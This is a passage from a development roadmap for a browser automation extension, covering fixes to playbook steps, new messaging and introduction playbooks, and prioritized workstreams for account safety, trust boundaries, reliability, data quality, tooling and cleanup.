| No data-driven step reuse | `callSteps` action + shared fragment library (`src/defaults/fragments.js`, stored/migrated/live-editable like selectors) + playbook-local `fragments`; validator checks fragment names and required args. |
| `typeText` into contenteditable could type into a stale selection | Caret moved into the target when the selection is elsewhere; contenteditable detected by attribute too. |
| New playbooks | `message-person` (find a connection by name → message, write-yourself or AI draft) and `intro-two` (group intro of two connections), built entirely from fragments; explicit Send review. |

---

## Workstreams & order

1. **WS-A Account safety (P0 content):** FL-01, FL-05, FL-06, FL-07, FL-08, FL-10, FL-11, FL-28. *Exit:* no path from page content, a link, or AI output to an unapproved write; limits enforced at one choke point.
2. **WS-B Local trust boundary (P0 sidecar/router):** FL-02, FL-03, FL-04, FL-09, FL-27, FL-44. Needs FL-30 first (testable sidecar). *Exit:* unauthenticated WS/HTTP clients and content scripts can't reach privileged actions.
3. **WS-C Reliability:** FL-15, FL-17, FL-21, FL-22, FL-23, FL-33. *Exit:* extension stays connected while Chrome is idle; schedules fire on time; no lost results.
4. **WS-D Playbook data quality:** FL-12, FL-13, FL-16, FL-42, FL-45, FL-52, then FL-18/FL-19. *Exit:* validator passes every default against its registry; fixture tests per playbook.
5. **WS-E Tooling:** FL-24, FL-25, FL-26, FL-31, FL-32, FL-47, FL-48. *Exit:* CI green on PRs; `dist/` drift fails CI.
6. **WS-F Cleanup & UX:** FL-20, FL-29, FL-34–FL-41, FL-43, FL-46, FL-49–FL-51.

**Global acceptance:** `npm test` green in CI; no P0/P1 open; manual smoke via the `run` skill: accept-invites with Load more, message-person, intro-two, and an AI playbook against the TrainLoop gateway.
